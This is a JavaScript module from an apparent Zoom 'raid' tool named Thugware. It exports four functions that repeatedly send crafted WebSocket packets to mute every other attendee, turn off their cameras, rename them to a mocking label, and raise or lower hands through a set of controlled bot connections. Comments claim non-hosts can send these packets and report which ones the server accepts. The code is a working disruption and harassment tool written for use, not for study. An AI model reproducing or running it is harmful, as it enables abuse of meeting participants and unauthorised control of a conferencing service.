// Raid / "vulnerability" modules: WebSocket requests about OTHER attendees.
// Most Zoom clients accept these packets even from non-hosts.
// Each export is called as Fn.call(sdk, button); `this` = SDK instance.
import utils from "../utils";

// Other attendees (excludes current user, deduped by userId).
// hooks.attendees is the real getter (normalizes attendeesList.attendeesMap).
function others(hooks) {
    const me = (() => {
        try { return hooks?.state?.meeting?.currentUser?.userId; } catch (e) { return undefined; }
    })();

    let list = [];
    try {
        const a = hooks?.attendees;
        list = a ? Array.from(a) : [];
    } catch (e) { list = []; }

    if (!list.length) {
        try {
            const m = hooks?.state?.meeting;
            if (Array.isArray(m?.attendees)) list = m.attendees;
            else if (Array.isArray(m?.participants)) list = m.participants;
        } catch (e) { /* ignore */ }
    }

    const seen = new Set();
    const out = [];
    for (const a of list) {
        if (!a || a.userId === undefined || a.userId === null) continue;
        if (me !== undefined && me !== null && a.userId === me) continue;
        if (seen.has(a.userId)) continue;
        seen.add(a.userId);
        out.push(a);
    }
    return out;
}

// Shared toggle scaffolding. Returns:
//   true      -> the module was switched OFF
//   undefined -> started
//   false     -> could not start (e.g. no attendees) -> caller returns false
//                so the panel reverts the button to OFF
function toggle(fn, sdk, button, name, defaultInterval, start) {
    if (fn.timer) {
        clearInterval(fn.timer);
        fn.timer = null;
        try { sdk?.hooks?.showToast?.(name + " off"); } catch (e) { /* ignore */ }
        return true;
    }

    const interval = utils.num(button?.moduleSettings?.interval, defaultInterval, 100, 60000);
    fn.attempts = 0;
    fn.stats = { sent: 0 };

    const tick = () => {
        try { start(interval); } catch (e) { console.warn("[Thugware] " + name, e); }
    };

    if (!start(interval)) return false;

    fn.timer = setInterval(tick, interval);
    try { sdk?.hooks?.showToast?.(name + " on (" + interval + "ms)"); } catch (e) { /* ignore */ }
    return undefined;
}

// 1) Force every other attendee to mute.
function ForceMuteAll(button) {
    const sdk = this;
    const hooks = sdk?.hooks;

    const start = () => {
        ForceMuteAll.attempts++;
        const targets = others(hooks);
        if (!targets.length) {
            if (!ForceMuteAll.timer) {
                try { hooks.showToast("ForceMuteAll: no attendees"); } catch (e) { /* ignore */ }
            }
            return false;
        }
        const evtMute = hooks.packets?.WS_AUDIO_MUTE_REQ ?? 8193;
        const evtStatus = hooks.actionPackets?.USER_NODE_AUDIO_STATUS_LIST ?? 51;
        for (const a of targets) {
            try {
                hooks.dispatchSocketMessage({ evt: evtMute, body: { id: a.userId, bMute: true } });
                ForceMuteAll.stats.sent++;
            } catch (e) { console.warn("[Thugware] ForceMuteAll", e); }
            try {
                // Action packet: same shape Actions.toggleMute uses ({add, remove, update}).
                hooks.dispatchSocketMessage({
                    evt: evtStatus,
                    body: { add: null, remove: null, update: [{ id: a.userId, muted: true }] }
                });
            } catch (e) { console.warn("[Thugware] ForceMuteAll", e); }
        }
        return true;
    };

    const r = toggle(ForceMuteAll, sdk, button, "ForceMuteAll", 300, start);
    if (r === true) return;       // switched off
    if (r === false) return false; // nothing to do -> button reverts
}

// 2) Raise hand for every attendee that is one of our bots; with
// settings.lower === "true"/true: lower the hands of those already raised.
// Live finding: Zoom's server ignores 4131 {bOn:true} for ANOTHER user's id
// (the host UI only ever sends bOn:false for others = "Lower Hand"; raising is
// always sent by the attendee's own connection with its own userId). So
// raising is done by driving each bot's own connection (window.bots), while
// lowering works straight from the host connection.
function FakeHandAll(button) {
    const sdk = this;
    const hooks = sdk?.hooks;
    const lower = (() => {
        const v = button?.moduleSettings?.lower;
        return v === true || v === "true";
    })();

    const start = () => {
        FakeHandAll.attempts++;
        const targets = others(hooks);
        if (!targets.length) {
            if (!FakeHandAll.timer) {
                try { hooks.showToast("FakeHandAll: no attendees"); } catch (e) { /* ignore */ }
            }
            return false;
        }
        const evt = hooks.packets?.WS_CONF_RAISE_LOWER_HAND_REQ ?? 4131;

        if (lower) {
            for (const a of targets) {
                if (!a.bRaiseHand) continue;
                try {
                    hooks.dispatchSocketMessage({ evt, body: { id: a.userId, bOn: false } });
                    FakeHandAll.stats.sent++;
                } catch (e) { console.warn("[Thugware] FakeHandAll", e); }
            }
            return true;
        }

        const bots = Array.isArray(window.bots) ? window.bots : [];
        for (const b of bots) {
            try {
                if (!b || !b.loaded) continue;
                const cu = b.hooks?.state?.meeting?.currentUser;
                if (!cu || cu.userId === undefined || cu.userId === null) continue;
                if (cu.bRaiseHand) continue;
                if (b.actions?.toggleHand) b.actions.toggleHand(true);
                else b.hooks.dispatchSocketMessage({ evt, body: { id: cu.userId, bOn: true } });
                FakeHandAll.stats.sent++;
            } catch (e) { console.warn("[Thugware] FakeHandAll", e); }
        }
        return true;
    };

    const r = toggle(FakeHandAll, sdk, button, "FakeHandAll", 500, start);
    if (r === true) return;
    if (r === false) return false;
}

// 3) Rename every other attendee.
// settings.name default "🤡 Thugware"; "{name}" -> original displayName, "{n}" -> running counter.
function RenameAll(button) {
    const sdk = this;
    const hooks = sdk?.hooks;
    const template = String(button?.moduleSettings?.name ?? "🤡 Thugware") || "🤡 Thugware";

    const start = () => {
        RenameAll.attempts++;
        const targets = others(hooks);
        if (!targets.length) {
            if (!RenameAll.timer) {
                try { hooks.showToast("RenameAll: no attendees"); } catch (e) { /* ignore */ }
            }
            return false;
        }
        const evt = hooks.packets?.WS_CONF_RENAME_REQ ?? 4109;
        let n = 0;
        for (const a of targets) {
            n++;
            const orig = a.displayName || "";
            let newName;
            if (template.includes("{name}")) newName = template.split("{name}").join(orig);
            else if (template.includes("{n}")) newName = template.split("{n}").join(String(n));
            else newName = template;
            if (!newName || newName === orig) continue;
            try {
                hooks.dispatchSocketMessage({
                    evt,
                    body: {
                        id: a.userId,
                        dn2: utils.zoomB64(newName),
                        olddn2: utils.zoomB64(orig),
                        targetID: a.userId
                    }
                });
                RenameAll.stats.sent++;
            } catch (e) { console.warn("[Thugware] RenameAll", e); }
        }
        return true;
    };

    const r = toggle(RenameAll, sdk, button, "RenameAll", 800, start);
    if (r === true) return;
    if (r === false) return false;
}

// 4) Turn every other attendee's camera off (bOn:true mutes video in Zoom protocol),
//    then one roster indication marking everyone's video off.
function CamOffAll(button) {
    const sdk = this;
    const hooks = sdk?.hooks;

    const start = () => {
        CamOffAll.attempts++;
        const targets = others(hooks);
        if (!targets.length) {
            if (!CamOffAll.timer) {
                try { hooks.showToast("CamOffAll: no attendees"); } catch (e) { /* ignore */ }
            }
            return false;
        }
        const evtVideo = hooks.packets?.WS_VIDEO_MUTE_VIDEO_REQ ?? 12297;
        const evtRoster = hooks.packets?.WS_CONF_ROSTER_INDICATION ?? 7937;
        for (const a of targets) {
            try {
                hooks.dispatchSocketMessage({ evt: evtVideo, body: { id: a.userId, bOn: true } });
                CamOffAll.stats.sent++;
            } catch (e) { console.warn("[Thugware] CamOffAll", e); }
        }
        try {
            hooks.dispatchSocketMessage({
                evt: evtRoster,
                body: {
                    add: null,
                    remove: null,
                    update: targets.map((a) => ({ id: a.userId, bVideoOn: false }))
                }
            });
        } catch (e) { console.warn("[Thugware] CamOffAll", e); }
        return true;
    };

    const r = toggle(CamOffAll, sdk, button, "CamOffAll", 500, start);
    if (r === true) return;
    if (r === false) return false;
}

export { ForceMuteAll, FakeHandAll, RenameAll, CamOffAll };
export default { ForceMuteAll, FakeHandAll, RenameAll, CamOffAll };
